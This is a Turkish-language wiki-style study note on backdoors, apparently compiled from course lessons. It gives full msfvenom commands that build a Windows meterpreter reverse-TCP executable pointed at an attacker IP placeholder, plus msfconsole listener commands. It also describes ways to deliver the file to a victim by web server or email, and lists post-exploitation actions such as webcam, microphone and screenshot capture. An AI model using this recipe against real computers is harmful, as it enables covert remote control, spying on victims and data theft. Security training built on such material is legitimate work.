---
baslik: "Backdoor (Arka Kapı)"
etiketler: [backdoor, trojan, payload, msfvenom, rat]
kategori: kavram
olusturulma: 2026-04-10
guncelleme: 2026-04-10
kaynak_sayisi: 5
ilgili_kaynaklar: [96 Backdoor Nedir.txt, 97 Msfvenom.txt, 98 Backdoor Oluşturmak.txt, 99 Web Sunucusu Çalıştırmak.txt, 100 Ekran Görüntülerini Ele Geçirmek.txt]
---

# Backdoor (Arka Kapı)

Backdoor, hedef bilgisayara yüklenen ve çalıştırıldığında saldırgana **uzaktan erişim** sağlayan yazılımdır. Kurban dosyaya çift tıkladığında saldırganın bilgisayarına (Kali Linux) gizli bir bağlantı düşer.

## Çalışma Mantığı

```
1. Saldırgan → MSFVenom ile .exe oluşturur
2. Dosya → Hedef bilgisayara aktarılır (sosyal mühendislik, web sunucu vb.)
3. Kurban → Dosyaya çift tıklar
4. Bağlantı → Saldırganın dinlediği MSF Console'a düşer
5. Saldırgan → Meterpreter session ile tam kontrol sağlar
```

## Payload Yapısı (Platform / Tip / Protokol)

| Bileşen | Açıklama | Örnek |
|---------|----------|-------|
| **Platform** | Hedef işletim sistemi | Windows, Linux, Android, iOS |
| **Tip** | Bağlantı türü | Meterpreter, Shell, DLL Inject |
| **Protokol** | Bağlantı yönü + protokol | Reverse TCP, Reverse HTTPS, Bind TCP |

### Reverse vs Bind
- **Reverse:** Hedef bilgisayar saldırgana bağlanır (tercih edilen — yakalanma olasılığı düşük)
- **Bind:** Saldırgan hedefe bağlanır (firewall'a yakalanma riski yüksek)

## Backdoor Oluşturma ([[msfvenom]])

```bash
msfvenom -p windows/meterpreter/reverse_tcp \
  LHOST=<saldırgan_ip> LPORT=8080 \
  -f exe -o mybackdoor.exe
```

## Bağlantı Dinleme (MSF Console)

```
msfconsole
use exploit/multi/handler
set payload windows/meterpreter/reverse_tcp
set LHOST <saldırgan_ip>
set LPORT 8080
exploit -j -z
```

## Dosya Aktarma Yöntemleri

1. **Apache Web Sunucusu:** `service apache2 start` → `/var/www/html/` altına dosya koyma
2. **Python HTTP Server:** `python3 -m http.server 8080`
3. Zip'leyip e-posta veya dosya paylaşım servisleri

## Meterpreter Sonrası Yetenekler

- `screenshot` — Ekran görüntüsü alma
- `webcam_snap` / `webcam_stream` — Kamera erişimi
- `record_mic` — Mikrofon kaydı
- `upload` / `download` — Dosya yükleme/indirme
- `shell` — Sistem komut satırı
- `sysinfo` — Sistem bilgisi

## İlgili Araçlar

- [[msfvenom]] — Payload üretici
- [[meterpreter]] — Gelişmiş session yönetimi
- [[thefatrat]] — FUD (Fully Undetectable) backdoor üretici
- [[metasploit]] — Exploit framework

## İlgili Sayfalar

- [[msfvenom]]
- [[meterpreter]]
- [[reverse-shell]]
- [[sosyal-muhendislik]]
- [[zararli-yazilim]]
- [[post-exploitation]]
- [[thefatrat]]
